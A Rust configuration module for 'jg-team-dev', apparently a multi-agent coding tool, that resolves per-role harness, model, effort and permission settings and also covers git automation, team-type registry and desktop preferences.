//! `~/.config/jg-team-dev/config.toml`, shared by the hub, the CLI and the app.

pub use crate::agents::{agents_path, AgentSetting, AgentSettings, TeamAgents};
use crate::model::{Harness, TaskStatus};
use serde::{Deserialize, Serialize};
use std::{
    collections::BTreeMap,
    path::{Path, PathBuf},
};

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Config {
    pub notifications: Notifications,
    pub timeouts: Timeouts,
    pub permissions: Permissions,
    pub commands: Commands,
    pub desktop: Desktop,
    pub team: Team,
    pub git: Git,
    pub independent_git_author: GitAuthor,
    /// Exact workspace paths and provider check names. Loaded on the host only.
    #[serde(skip_serializing_if = "BTreeMap::is_empty")]
    pub verification: BTreeMap<String, crate::pipeline::Verification>,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct GitAuthor {
    pub name: String,
    pub email: String,
}

impl GitAuthor {
    pub fn is_valid(&self) -> bool {
        let valid = |value: &str| !value.is_empty() && value == value.trim()
            && !value.chars().any(|c| c.is_control() || c == '<' || c == '>');
        valid(&self.name) && valid(&self.email)
            && self.email.contains('@') && !self.email.chars().any(char::is_whitespace)
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Team {
    /// Harness for team sessions: `claude-code`, `opencode`, `antigravity`, `claude-ds` or `codex`. Below each role's
    /// built-in default (`role_defaults`), so it applies to roles without one; else `claude-code`.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub harness: String,
    /// Model for team sessions: an alias such as `opus` (Claude Code), `provider/model` (OpenCode),
    /// or a full model name, on this table's harness. Below each role's built-in default; else `opus`.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub model: String,
    /// Effort level (`EFFORT_LEVELS`). Below each role's built-in default; else `medium`.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub effort: String,
    /// Permission mode (`claude --permission-mode`); only prompts it can't settle reach the app.
    pub permission_mode: String,
    /// Per-skill settings (`[team.skills.coder]`, `[team.skills.coordinator]`, …).
    #[serde(skip_serializing_if = "BTreeMap::is_empty")]
    pub skills: BTreeMap<String, SkillSettings>,
    /// How many Board tasks the team works at once (Working, Testing, Review), 1 to 3 (K12).
    pub wip_limit: u8,
}

/// How a project's team uses its Board.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TeamType {
    #[default]
    Default,
    Independent,
}

impl TeamType {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Default => "default",
            Self::Independent => "independent",
        }
    }
}

impl Default for Team {
    fn default() -> Self {
        Self {
            harness: String::new(),
            model: String::new(),
            effort: String::new(),
            permission_mode: "auto".into(),
            skills: BTreeMap::new(),
            wip_limit: 1,
        }
    }
}

/// The range a WIP limit is clamped to: at least one task, at most the 3-worker limit.
pub const WIP_LIMIT_RANGE: (u8, u8) = (1, 3);

/// Model and effort (on `claude-code`) when neither the config nor the role's built-in default sets them.
pub const DEFAULT_MODEL: &str = "opus";
pub const DEFAULT_EFFORT: &str = "medium";

/// Every effort level a role may name, lowest first. Each harness supports some of them
/// (`harness::effort_levels`).
pub const EFFORT_LEVELS: &[&str] = &["low", "medium", "high", "xhigh", "max", "ultra"];

/// The effort levels of Claude Code (`claude --effort`) and Antigravity (`agy --effort`): all
/// but `ultra`, which only Codex has; `ultra` runs there as `max`.
pub const CLAUDE_EFFORT_LEVELS: &[&str] = &["low", "medium", "high", "xhigh", "max"];

/// Settings that override the team defaults, for one skill or for one project.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct SkillSettings {
    /// `claude-code`, `opencode`, `antigravity`, `claude-ds` or `codex`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub harness: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub effort: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub permission_mode: Option<String>,
    /// Tools allowed without asking (`claude --allowedTools`), e.g. `["Bash(cargo test:*)"]`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub allowed_tools: Option<Vec<String>>,
    /// Tools the session may not use (`claude --disallowedTools`).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub disallowed_tools: Option<Vec<String>>,
    /// Context size in tokens at which Claude Code compacts the session (`autoCompactWindow`,
    /// 100000 to 1000000); 0 leaves it to Claude Code. The Coordinator defaults to
    /// [`COORDINATOR_COMPACT_WINDOW`], the top of the range: compaction is only a hard safety net,
    /// the `reset_window` reset manages its context.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub compact_window: Option<u64>,
    /// Context reset threshold for the Claude Code Coordinator. Defaults to 80,000.
    /// Set 0 to disable.
    /// Codex Coordinators use native compaction and ignore this setting.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub reset_window: Option<u64>,
    /// What a worker runs on instead when `harness` cannot run here (its program is missing):
    /// `[team.skills.coder.fallback]`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub fallback: Option<FallbackSettings>,
}

/// `[team.skills.<role>.fallback]`: harness, model and effort used when the role's harness
/// cannot run. Unset fields come from the role's resolved settings on `claude-code`.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(default)]
pub struct FallbackSettings {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub harness: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub effort: Option<String>,
}

/// Default `compact_window` of the Coordinator: the top of Claude Code's range, so that Claude's
/// auto-compact fires only as a hard safety net and the JG reset ([`COORDINATOR_RESET_WINDOW`])
/// is the one context manager. This is the documented ceiling: a Coordinator that never reaches a
/// safe point to reset keeps growing until here, then Claude compacts it.
pub const COORDINATOR_COMPACT_WINDOW: u64 = 1_000_000;

/// Default `reset_window` of the Coordinator: the context size at which it is told to reset.
/// It must stay below [`COORDINATOR_COMPACT_WINDOW`]: the reset comes first, at a safe point, and
/// compaction only catches a Coordinator that keeps growing before it reaches one.
pub const COORDINATOR_RESET_WINDOW: u64 = 80_000;
const _: () = assert!(COORDINATOR_RESET_WINDOW < COORDINATOR_COMPACT_WINDOW);

/// The range Claude Code accepts for `autoCompactWindow`.
pub const COMPACT_WINDOW_RANGE: (u64, u64) = (100_000, 1_000_000);

impl SkillSettings {
    /// Fills what `self` leaves unset from `other`.
    fn or(self, other: &SkillSettings) -> SkillSettings {
        SkillSettings {
            harness: self.harness.or_else(|| other.harness.clone()),
            model: self.model.or_else(|| other.model.clone()),
            effort: self.effort.or_else(|| other.effort.clone()),
            permission_mode: self.permission_mode.or_else(|| other.permission_mode.clone()),
            allowed_tools: self.allowed_tools.or_else(|| other.allowed_tools.clone()),
            disallowed_tools: self.disallowed_tools.or_else(|| other.disallowed_tools.clone()),
            compact_window: self.compact_window.or(other.compact_window),
            reset_window: self.reset_window.or(other.reset_window),
            fallback: self.fallback.or_else(|| other.fallback.clone()),
        }
    }
}

/// The built-in settings of a role (PRD E1). A role setting in the user's or the project's config
/// replaces their harness, model and effort as a whole; a `[team]` value does not (`run_unit`).
///
/// The coder's default runs on Antigravity; where `agy` is missing it falls back to Claude Code
/// with `sonnet`. `opus` is Claude Code's alias for its newest Opus model (Opus 5.5 today).
pub fn role_defaults(role: &str) -> SkillSettings {
    let set = |harness: Option<&str>, model: &str, effort: &str| SkillSettings {
        harness: harness.map(str::to_owned),
        model: Some(model.into()),
        effort: Some(effort.into()),
        ..SkillSettings::default()
    };
    match role {
        crate::model::COORDINATOR => set(Some("claude-code"), "opus", "medium"),
        "coder" => SkillSettings {
            fallback: Some(FallbackSettings {
                harness: Some("claude-code".into()),
                model: Some("sonnet".into()),
                effort: Some("medium".into()),
            }),
            ..set(Some("antigravity"), "gemini-3.8-flash-medium", "medium")
        },
        "reviewer" => set(Some("claude-code"), "opus", "medium"),
        "git-coder" => set(Some("claude-code"), "sonnet", "low"),
        crate::team::SPEC_BUILDER => set(Some("codex"), "gpt-5.4-mini", "medium"),
        _ => SkillSettings::default(),
    }
}

/// `.team/config.toml` in a project: the same `[team]` table as the user config, applied on top.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(default)]
struct ProjectConfig {
    team: ProjectTeam,
}

#[derive(Debug, Clone, Default, Deserialize)]
#[serde(default)]
struct ProjectTeam {
    #[serde(flatten)]
    defaults: SkillSettings,
    skills: BTreeMap<String, SkillSettings>,
    wip_limit: Option<u8>,
    #[serde(rename = "type")]
    team_type: Option<TeamType>,
}

/// What a team session with one skill is started with.
#[derive(Debug, Clone, PartialEq)]
pub struct SessionSettings {
    pub harness: Harness,
    pub model: String,
    pub effort: String,
    pub permission_mode: String,
    pub allowed_tools: Vec<String>,
    pub disallowed_tools: Vec<String>,
    /// `autoCompactWindow` for the session; `None` leaves it to Claude Code.
    pub compact_window: Option<u64>,
    /// Context reset threshold for the Coordinator. `None` disables the limit.
    pub reset_window: Option<u64>,
    /// What to run on when `harness` cannot run here.
    pub fallback: Option<Fallback>,
}

/// A resolved `[team.skills.<role>.fallback]`.
#[derive(Debug, Clone, PartialEq)]
pub struct Fallback {
    pub harness: Harness,
    pub model: String,
    pub effort: String,
}

impl SessionSettings {
    /// These settings on the fallback harness, if the role has one.
    pub fn on_fallback(&self) -> Option<SessionSettings> {
        let f = self.fallback.as_ref()?;
        Some(SessionSettings { harness: f.harness, model: f.model.clone(), effort: f.effort.clone(), fallback: None, ..self.clone() })
    }

    /// `coder · Antigravity · gemini-3.8-flash-medium · medium`, for chat headers and logs.
    pub fn describe(&self, role: &str) -> String {
        format!("{role} · {} · {} · {}", self.harness.label(), self.model, self.effort)
    }
}

/// The project config file that applies to `folder`: the nearest `.team/config.toml` above it.
/// Found from a coder's worktree too, since worktrees live in `.team/worktrees/`.
pub fn project_config_path(folder: &Path) -> Option<PathBuf> {
    folder.ancestors().map(|d| d.join(".team").join("config.toml")).find(|p| p.is_file())
}

/// The `[team]` table of the project config that applies to `folder` (empty when none).
fn project_team(folder: &Path) -> ProjectTeam {
    project_config_path(folder)
        .and_then(|path| {
            let text = std::fs::read_to_string(&path).ok()?;
            toml::from_str::<ProjectConfig>(&text)
                .map_err(|e| eprintln!("jg-team-dev: ignoring invalid {}: {e}", path.display()))
                .ok()
        })
        .unwrap_or_default()
        .team
}

/// The `[team] type` of `project`'s own `.team/config.toml`, for the one-time registry
/// migration only. Nested project configs are never consulted.
pub(crate) fn project_type(project: &Path) -> TeamType {
    let path = project.join(".team").join("config.toml");
    let Ok(text) = std::fs::read_to_string(&path) else {
        return TeamType::Default;
    };
    toml::from_str::<ProjectConfig>(&text)
        .map(|config| config.team.team_type.unwrap_or_default())
        .unwrap_or_else(|e| {
            eprintln!("jg-team-dev: ignoring invalid {}: {e}", path.display());
            TeamType::Default
        })
}

/// A non-empty string, or `None`.
fn set(value: &str) -> Option<String> {
    Some(value.trim().to_string()).filter(|v| !v.is_empty())
}

impl Team {
    /// Settings for `skill` in `folder`. When `<folder>/.team/agents.json` exists (saved when the
    /// team started), its harness, model and effort replace the resolved ones. Otherwise harness,
    /// model and effort come whole from the first of: the project's `[team.skills.<skill>]`, the
    /// user's `[team.skills.<skill>]`, the role's built-in default (`role_defaults`), the
    /// project's `[team]`, the user's `[team]`, then `claude-code` with `DEFAULT_MODEL` and
    /// `DEFAULT_EFFORT` (`run_unit`). The other settings: the most specific wins, field by field.
    /// Invalid values are replaced (see `check`).
    pub fn for_skill(&self, skill: &str, folder: &Path) -> SessionSettings {
        self.for_skill_in(&crate::paths::data_dir(), skill, folder)
    }

    /// [`for_skill`](Self::for_skill) with the data directory passed in, so tests never read or
    /// write the host's team registry.
    pub fn for_skill_in(&self, data_dir: &Path, skill: &str, folder: &Path) -> SessionSettings {
        self.resolve_for_folder_in(data_dir, skill, folder).0
    }

    /// Like `for_skill`, with a warning for each setting that was invalid and replaced.
    pub fn for_skill_checked(&self, skill: &str, folder: &Path) -> (SessionSettings, Vec<String>) {
        self.resolve_for_folder(skill, folder)
    }

    /// Settings for `skill` resolved from the user config alone without any project folder
    /// (no workspace `agents.json` and no project `config.toml`).
    /// The Coordinator is kept on Claude Code.
    pub fn for_user(&self, skill: &str) -> SessionSettings {
        self.resolve_without_project(skill).0
    }

    /// Like `for_user`, with any warnings for invalid settings.
    pub fn resolve_without_project(&self, skill: &str) -> (SessionSettings, Vec<String>) {
        self.resolve(skill, &ProjectTeam::default())
    }

    pub(crate) fn resolve_unlocked(&self, skill: &str, folder: &Path) -> (SessionSettings, Vec<String>) {
        self.resolve(skill, &project_team(folder))
    }

    fn resolve_for_folder(&self, skill: &str, folder: &Path) -> (SessionSettings, Vec<String>) {
        self.resolve_for_folder_in(&crate::paths::data_dir(), skill, folder)
    }

    fn resolve_for_folder_in(&self, data_dir: &Path, skill: &str, folder: &Path) -> (SessionSettings, Vec<String>) {
        let (mut settings, mut warnings) = self.resolve_unlocked(skill, folder);
        if let Some(saved) = TeamAgents::load(folder).and_then(|mut a| a.roles.remove(skill)) {
            let harness = if skill == crate::model::COORDINATOR && !crate::harness::can_coordinate(saved.harness) {
                warnings.push(format!(
                    "coordinator: the Coordinator runs on Claude Code or Codex only, not {}; using claude-code",
                    saved.harness.label()
                ));
                Harness::ClaudeCode
            } else {
                saved.harness
            };
            let effort = check_effort(skill, harness, Some(&saved.effort), &mut warnings);
            settings.harness = harness;
            settings.model = saved.model;
            settings.effort = effort;
        }
        // The sandbox is the boundary for an independent team, so its sessions never prompt.
        // The type comes from the host registry, never from the project file.
        if self.team_type_in(data_dir, folder) == TeamType::Independent {
            settings.permission_mode = "bypassPermissions".into();
        }
        (settings, warnings)
    }

    /// The warnings of every role in `folder` (`None`: the user config alone), for the app's
    /// Settings and for `jg-team-dev worker`.
    pub fn warnings(&self, folder: Option<&Path>) -> Vec<String> {
        let project = folder.map(project_team).unwrap_or_default();
        let mut out = Vec::new();
        for role in roles() {
            for w in self.resolve(role, &project).1 {
                if !out.contains(&w) {
                    out.push(w);
                }
            }
        }
        out
    }

    /// The WIP limit for the workspace `folder`: the project's `[team] wip_limit`, else the
    /// user's, clamped to `WIP_LIMIT_RANGE`.
    pub fn wip_limit(&self, folder: &Path) -> u8 {
        self.resolve_wip_limit(&project_team(folder))
    }

    pub fn confined_wip_limit(&self, folder: &Path) -> std::io::Result<u8> {
        let path = Path::new(".team/config.toml");
        let project = match crate::confined::read(folder, path, 1024 * 1024) {
            Ok(text) => toml::from_str::<ProjectConfig>(&text)
                .map_err(|_| std::io::Error::from(std::io::ErrorKind::InvalidData))?.team,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => ProjectTeam::default(),
            Err(e) => return Err(e),
        };
        Ok(self.resolve_wip_limit(&project))
    }

    /// The team type for `folder`, from the host-side registry. A project with no registry entry
    /// adopts its project root's `[team] type` once when that type is `independent` (the one-time
    /// migration for teams created before the registry); after that the project config cannot
    /// change the type (the sandbox can write it). Registry errors fail closed to independent.
    pub fn team_type(&self, folder: &Path) -> TeamType {
        match self.try_team_type(folder) {
            Ok(team_type) => team_type,
            Err(error) => {
                eprintln!("jg-team-dev: could not resolve the team type for {}: {error}", folder.display());
                TeamType::Independent
            }
        }
    }

    /// [`team_type`](Self::team_type) with the data directory passed in, so tests never read or
    /// write the host's team registry.
    pub fn team_type_in(&self, data_dir: &Path, folder: &Path) -> TeamType {
        match self.try_team_type_in(data_dir, folder) {
            Ok(team_type) => team_type,
            Err(error) => {
                eprintln!("jg-team-dev: could not resolve the team type for {}: {error}", folder.display());
                TeamType::Independent
            }
        }
    }

    /// Resolves the host-side type and returns registry failures to launch callers so they can
    /// stop before starting an agent.
    pub fn try_team_type(&self, folder: &Path) -> std::io::Result<TeamType> {
        self.try_team_type_in(&crate::paths::data_dir(), folder)
    }

    /// [`try_team_type`](Self::try_team_type) with a private data directory for tests.
    pub fn try_team_type_in(&self, data_dir: &Path, folder: &Path) -> std::io::Result<TeamType> {
        // One-time migration for a team created before the registry existed. The initialized
        // marker distinguishes a fresh host from a lost registry. Ownership and migration happen
        // under the same registry lock so a nested default cannot race an independent parent.
        crate::registry::resolve_team_type_for_path(data_dir, folder, project_type)
    }

    /// Records `folder`'s team type on the host when it has no registry entry. The host calls
    /// this when it starts a team, so reconnect knows a default team as well as an independent one.
    pub fn register(&self, folder: &Path) -> std::io::Result<TeamType> {
        self.register_in(&crate::paths::data_dir(), folder)
    }

    /// [`register`](Self::register) with the data directory passed in.
    pub fn register_in(&self, data_dir: &Path, folder: &Path) -> std::io::Result<TeamType> {
        crate::registry::register_team_type_for_path(data_dir, folder, project_type)
    }

    /// Writes `team_type` to the host registry, and to the project config for display.
    pub fn set_team_type(&self, folder: &Path, team_type: TeamType) -> std::io::Result<()> {
        self.set_team_type_in(&crate::paths::data_dir(), folder, team_type)
    }

    /// [`set_team_type`](Self::set_team_type) with the data directory passed in, so tests never
    /// write the host's team registry.
    pub fn set_team_type_in(&self, data_dir: &Path, folder: &Path, team_type: TeamType) -> std::io::Result<()> {
        let project =
            crate::registry::set_team_type_for_path(data_dir, folder, team_type, project_type)?;
        // The project config is only a display copy now. Its write cannot change the sandbox
        // decision, so a read-only project folder does not fail the switch.
        if let Err(error) = write_project_type(&project, team_type) {
            eprintln!(
                "jg-team-dev: could not write {} (the team type is saved on the host): {error}",
                project.join(".team").join("config.toml").display()
            );
        }
        Ok(())
    }

    fn resolve_wip_limit(&self, project: &ProjectTeam) -> u8 {
        project.wip_limit.unwrap_or(self.wip_limit).clamp(WIP_LIMIT_RANGE.0, WIP_LIMIT_RANGE.1)
    }

    /// The user's `[team]` table as settings, for the precedence chain.
    fn user_defaults(&self) -> SkillSettings {
        SkillSettings {
            harness: set(&self.harness),
            model: set(&self.model),
            effort: set(&self.effort),
            permission_mode: set(&self.permission_mode),
            ..SkillSettings::default()
        }
    }

    fn resolve(&self, skill: &str, project: &ProjectTeam) -> (SessionSettings, Vec<String>) {
        let none = SkillSettings::default();
        let builtin = role_defaults(skill);
        let user_skill = self.skills.get(skill).unwrap_or(&none);
        let project_skill = project.skills.get(skill).unwrap_or(&none);
        let user_defaults = self.user_defaults();
        // Harness, model and effort come as one unit from one layer (`run_unit`); the other
        // settings merge field by field, the most specific first.
        let unit = run_unit(&[project_skill, user_skill, &builtin, &project.defaults, &user_defaults]);
        let merged = project_skill
            .clone()
            .or(&project.defaults)
            .or(user_skill)
            .or(&user_defaults)
            .or(&builtin);
        let mut warnings = Vec::new();
        let harness = check_harness(skill, unit.harness.as_deref(), &mut warnings);
        let model = unit.model.unwrap_or_else(|| DEFAULT_MODEL.into());
        let effort = check_effort(skill, harness, unit.effort.as_deref(), &mut warnings);
        let fallback = merged.fallback.map(|f| {
            let harness = check_harness(skill, f.harness.as_deref().or(Some("claude-code")), &mut warnings);
            Fallback {
                harness,
                model: f.model.unwrap_or_else(|| DEFAULT_MODEL.into()),
                effort: check_effort(skill, harness, f.effort.as_deref(), &mut warnings),
            }
        });
        let compact_window = match merged.compact_window {
            Some(0) => None,
            Some(w) => Some(w.clamp(COMPACT_WINDOW_RANGE.0, COMPACT_WINDOW_RANGE.1)),
            None => (skill == crate::model::COORDINATOR).then_some(COORDINATOR_COMPACT_WINDOW),
        };
        let reset_window = match merged.reset_window {
            _ if skill != crate::model::COORDINATOR => None,
            _ if skill == crate::model::COORDINATOR && harness == Harness::Codex => None,
            Some(0) => None,
            Some(w) => Some(w),
            None => Some(COORDINATOR_RESET_WINDOW),
        };
        if let (Some(reset), Some(compact)) = (reset_window, compact_window)
            && reset >= compact
        {
            warnings.push(format!(
                "{skill}: reset_window {reset} is not below compact_window {compact}; the session compacts before it is told to reset"
            ));
        }
        let settings = SessionSettings {
            harness,
            model,
            effort,
            permission_mode: merged.permission_mode.unwrap_or_else(|| "auto".into()),
            allowed_tools: merged.allowed_tools.unwrap_or_default(),
            disallowed_tools: merged.disallowed_tools.unwrap_or_default(),
            compact_window,
            reset_window,
            fallback,
        };
        (settings, warnings)
    }
}

/// Writes `team_type` into `project`'s `.team/config.toml` without dropping other keys. This is
/// only the human-readable copy; the host registry is authoritative.
fn write_project_type(project: &Path, team_type: TeamType) -> std::io::Result<()> {
    let path = project.join(".team").join("config.toml");
    let mut config = match std::fs::read_to_string(&path) {
        Ok(text) => toml::from_str::<toml::Value>(&text).map_err(std::io::Error::other)?,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            toml::Value::Table(toml::map::Map::new())
        }
        Err(error) => return Err(error),
    };
    let config_table = config.as_table_mut().ok_or_else(|| {
        std::io::Error::new(std::io::ErrorKind::InvalidData, "project config must be a TOML table")
    })?;
    let team = config_table
        .entry("team")
        .or_insert_with(|| toml::Value::Table(toml::map::Map::new()));
    let team_table = team.as_table_mut().ok_or_else(|| {
        std::io::Error::new(std::io::ErrorKind::InvalidData, "project config [team] must be a TOML table")
    })?;
    team_table.insert("type".into(), toml::Value::String(team_type.as_str().into()));
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    let text = toml::to_string_pretty(&config).map_err(std::io::Error::other)?;
    std::fs::write(path, text)
}

/// The harness, model and effort of a role, from `layers`, most specific first. The first layer
/// that sets any of them decides the harness: its own, else `claude-code`, never a lower layer's.
/// A model or effort it leaves unset comes from the next layer on that same harness, else the
/// built-in `[team]` (`DEFAULT_MODEL`, `DEFAULT_EFFORT`).
fn run_unit(layers: &[&SkillSettings]) -> SkillSettings {
    let harness_of = |l: &SkillSettings| l.harness.clone().unwrap_or_else(|| "claude-code".into());
    let sets_any = |l: &&&SkillSettings| l.harness.is_some() || l.model.is_some() || l.effort.is_some();
    let Some(first) = layers.iter().position(|l| sets_any(&l)) else { return SkillSettings::default() };
    let harness = harness_of(layers[first]);
    let same = || layers[first..].iter().filter(|l| sets_any(l) && harness_of(l).trim() == harness.trim());
    SkillSettings {
        model: same().find_map(|l| l.model.clone()),
        effort: same().find_map(|l| l.effort.clone()),
        harness: Some(harness),
        ..SkillSettings::default()
    }
}

/// Every role the config may set: the Coordinator and the worker skills.
pub fn roles() -> impl Iterator<Item = &'static str> {
    std::iter::once(crate::model::COORDINATOR).chain(crate::team::WORKER_SKILLS.iter().copied())
}

/// A known worker harness, else `claude-code` with a warning. The Coordinator runs on Claude Code
/// or Codex only (`harness::can_coordinate`).
fn check_harness(role: &str, value: Option<&str>, warnings: &mut Vec<String>) -> Harness {
    let Some(name) = value.map(str::trim).filter(|v| !v.is_empty()) else { return Harness::ClaudeCode };
    match name.parse::<Harness>() {
        Ok(Harness::Custom) | Err(_) => {
            warnings.push(format!(
                "{role}: unknown harness `{name}` (use claude-code, opencode, antigravity, claude-ds or codex); using claude-code"
            ));
            Harness::ClaudeCode
        }
        Ok(h) if role == crate::model::COORDINATOR && !crate::harness::can_coordinate(h) => {
            warnings.push(format!("coordinator: the Coordinator runs on Claude Code or Codex only, not {}; using claude-code", h.label()));
            Harness::ClaudeCode
        }
        Ok(h) => h,
    }
}

/// The effort as the harness takes it. An unknown level falls back to `medium` with a warning;
/// a known level the harness lacks maps to the nearest lower one it has (PRD H3).
fn check_effort(role: &str, harness: Harness, value: Option<&str>, warnings: &mut Vec<String>) -> String {
    let level = value.map(str::trim).filter(|v| !v.is_empty()).unwrap_or(DEFAULT_EFFORT);
    if !EFFORT_LEVELS.contains(&level) {
        warnings.push(format!(
            "{role}: unknown effort `{level}` (use {}); using {DEFAULT_EFFORT}",
            EFFORT_LEVELS.join(", ")
        ));
        return DEFAULT_EFFORT.into();
    }
    match crate::harness::nearest_effort(harness, level) {
        Some(l) if l != level => {
            warnings.push(format!("{role}: {} has no effort `{level}`; using {l}", harness.label()));
            l.into()
        }
        _ => level.into(),
    }
}

fn default_legacy_style() -> String {
    "default".into()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Desktop {
    /// `system`, `light` or `dark`.
    pub theme: String,
    /// `jg-violet`, `default`, `tokyo-night` or `dracula`.
    #[serde(default = "default_legacy_style")]
    pub style: String,
    /// UI font family (a static, non-variable font); Noto Sans, DejaVu Sans or Liberation Sans when unset.
    pub font: Option<String>,
    /// Scales the whole window (1.0 = 100%).
    pub zoom: f32,
    /// Size of chat text in pixels; the rest of the text scales with it.
    pub text_size: u16,
    /// Show the jg-team-dev icon in the system tray (StatusNotifierItem), with a dot for unread messages.
    pub tray: bool,
    /// The left side bar (sessions, workspaces) is collapsed to a thin strip.
    pub left_bar_collapsed: bool,
    /// The right side bar (the IDE file picker) is collapsed to a thin strip.
    pub right_bar_collapsed: bool,
}

impl Desktop {
    pub const ZOOM_RANGE: (f32, f32) = (0.8, 2.0);
    pub const TEXT_SIZE_RANGE: (u16, u16) = (12, 24);
    pub const DEFAULT_TEXT_SIZE: u16 = 16;
}

impl Default for Desktop {
    fn default() -> Self {
        Self {
            theme: "system".into(),
            style: "jg-violet".into(),
            font: None,
            zoom: 1.0,
            text_size: Self::DEFAULT_TEXT_SIZE,
            tray: true,
            left_bar_collapsed: false,
            right_bar_collapsed: false,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Permissions {
    /// When agents' permission prompts go to the app:
    /// `auto` — when nobody is at the agent's terminal (background session or listen mode on),
    /// `always`, or `never` (the terminal prompt only).
    pub route: String,
}

impl Default for Permissions {
    fn default() -> Self {
        Self { route: "auto".into() }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Notifications {
    pub enabled: bool,
    /// Notify for plain chat messages too, not only notifications/questions/permissions.
    pub messages: bool,
}

impl Default for Notifications {
    fn default() -> Self {
        Self { enabled: true, messages: true }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct Timeouts {
    /// How long a permission request waits for you before falling back to the terminal prompt.
    pub permission_secs: u64,
    /// Default wait for `chat_ask`.
    pub question_secs: u64,
    /// How long a session in listen mode stays parked when its turn ends.
    pub listen_secs: u64,
}

impl Default for Timeouts {
    fn default() -> Self {
        Self { permission_secs: 120, question_secs: 900, listen_secs: 3000 }
    }
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Commands {
    /// Absolute path to `claude`; recorded by `jg-team-dev connect claude-code`.
    pub claude: Option<String>,
    /// Absolute path to `opencode`; recorded by `jg-team-dev connect opencode`.
    pub opencode: Option<String>,
    /// Absolute path to Antigravity's `agy`, for workers on the `antigravity` harness.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub antigravity: Option<String>,
    /// Absolute path to the OpenAI Codex CLI `codex`, for workers on the `codex` harness.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub codex: Option<String>,
    /// The Claude Code config dir of workers on the `claude-ds` harness (`CLAUDE_CONFIG_DIR`;
    /// its `settings.json` names the endpoint, token and model). A leading `~/` is the home
    /// folder. Unset: `~/.claude-opencode`. The `claude` program is `claude` above.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub claude_ds_config_dir: Option<String>,
    /// Terminal used to reopen sessions. `{cwd}` is replaced by the session folder and the
    /// agent command is appended, e.g. `["kitty", "--directory", "{cwd}", "--"]`.
    pub terminal: Option<Vec<String>>,
}

/// `[git]`: what the team does on its own after Review approves. Each step ON = the team does it;
/// OFF = the card waits in that step's column for the user. Nothing is ever done on main.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
#[serde(from = "GitRaw")]
pub struct Git {
    /// Legacy switch for committing on the task's own branch.
    #[serde(skip_serializing_if = "is_false")]
    pub auto_commit: bool,
    /// The task branch's name: `{key}` (jgt-31), `{slug}` and `{title}` are replaced. Empty =
    /// `jgt/{key}` (`DEFAULT_BRANCH_PATTERN`).
    #[serde(skip_serializing_if = "String::is_empty")]
    pub branch_pattern: String,
    /// Legacy switch for pushing the task branch.
    #[serde(skip_serializing_if = "is_false")]
    pub auto_push: bool,
    /// Legacy switch for opening a pull request.
    #[serde(skip_serializing_if = "is_false")]
    pub auto_open_pr: bool,
    /// Merge that pull request.
    pub auto_merge_pr: bool,
}

fn is_false(value: &bool) -> bool { !*value }

/// `[git]` as it is on disk, old keys included: `auto_merge` (the local merge, until JGT-31)
/// becomes `auto_open_pr`, `allow_main` is read and dropped.
#[derive(Debug, Default, Deserialize)]
#[serde(default)]
struct GitRaw {
    auto_commit: Option<bool>,
    branch_pattern: Option<String>,
    auto_push: Option<bool>,
    auto_open_pr: Option<bool>,
    auto_merge_pr: Option<bool>,
    auto_merge: Option<bool>,
    #[allow(dead_code)]
    allow_main: Option<bool>,
}

impl From<GitRaw> for Git {
    fn from(raw: GitRaw) -> Self {
        Git {
            auto_commit: raw.auto_commit.unwrap_or(false),
            branch_pattern: raw.branch_pattern.unwrap_or_default().trim().to_string(),
            auto_push: raw.auto_push.unwrap_or(false),
            auto_open_pr: raw.auto_open_pr.or(raw.auto_merge).unwrap_or(false),
            auto_merge_pr: raw.auto_merge_pr.unwrap_or(false),
        }
    }
}

/// The branch pattern used when `[git] branch_pattern` is empty.
pub const DEFAULT_BRANCH_PATTERN: &str = "jgt/{key}";

/// The longest `{slug}` in a branch name.
const SLUG_MAX: usize = 40;

/// The longest `{title}` in a branch name.
const TITLE_MAX: usize = 60;

/// The longest branch name produced by `branch_name`.
const BRANCH_MAX: usize = 100;

/// What the workspace can do: without a remote nothing is pushed, without `gh` no pull request
/// is opened or merged. The default is both there (folders that are not checked).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct GitCaps {
    /// The repository has a git remote.
    pub remote: bool,
    /// The `gh` program is on PATH.
    pub gh: bool,
}

impl Default for GitCaps {
    fn default() -> Self {
        Self { remote: true, gh: true }
    }
}
